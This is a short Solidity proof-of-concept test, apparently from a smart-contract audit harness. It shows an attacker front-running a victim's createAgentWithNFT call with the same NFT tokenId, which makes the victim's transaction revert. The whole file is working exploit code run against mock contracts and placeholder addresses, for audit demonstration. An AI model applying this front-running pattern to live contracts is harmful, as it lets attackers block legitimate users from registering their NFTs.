// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9005_L00_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("front_run", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address victim = address(0xBEEF);
        address attacker = address(0xE71);
        nft.mint(victim, 1);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Attacker front-runs with the same tokenId
        vm.prank(attacker);
        blueprint.createAgentWithNFT(projectId, "proposal", workerAddress, "https://server", 1);

        // Victim's transaction now reverts: tokenId consumed by attacker
        vm.expectRevert("NFT token id already used");
        vm.prank(victim);
        blueprint.createAgentWithNFT(projectId, "proposal", workerAddress, "https://server", 1);
    }
}
